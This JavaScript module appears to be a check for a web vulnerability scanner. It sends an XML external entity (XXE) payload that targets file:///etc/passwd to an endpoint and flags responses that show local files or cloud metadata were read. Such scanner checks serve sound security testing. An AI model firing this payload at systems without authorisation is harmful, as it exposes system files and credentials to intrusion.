'use strict';

module.exports = {
  id: 'xxe',
  name: 'XML external entity (XXE)',
  category: 'Injection',
  severity: 'High',
  description: 'Posts an XML document with an external entity pointing at a local file. A response containing the file marker proves the parser resolved the entity; the same primitive can reach internal HTTP services and cloud metadata.',
  tags: ['xxe', 'xml', 'file-read'],
  params: [
    { name: 'path', label: 'XML endpoint', default: '/xxe', placeholder: '/api/import' },
    { name: 'file', label: 'Entity target', default: 'file:///etc/passwd' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/xxe');
    const file = String(ctx.params.file || 'file:///etc/passwd');
    const xml = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "${file}"> ]>
<root><name>&xxe;</name></root>`;
    const res = await ctx.http(path, {
      method: 'POST',
      headers: { 'Content-Type': 'application/xml' },
      body: xml,
    });
    if (!res.ok) { ctx.log(`request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const markers = [
      { re: /root:x:0:0:/, label: 'file read' },
      { re: /\[extensions\]/i, label: 'Windows file read' },
      { re: /ami-id|instance-id/i, label: 'metadata read' },
    ];
    const hit = markers.find((marker) => marker.re.test(body));
    ctx.log(`status ${res.status}, entity resolved=${Boolean(hit)}`);
    if (!hit) return;
    ctx.finding({
      severity: 'High',
      title: `XXE: ${hit.label} via external entity`,
      endpoint: res.url,
      payload: file,
      confidence: 'confirmed',
      evidence: { status: res.status, entity: file, marker: hit.label, sample: body.slice(0, 500) },
    });
  },
};
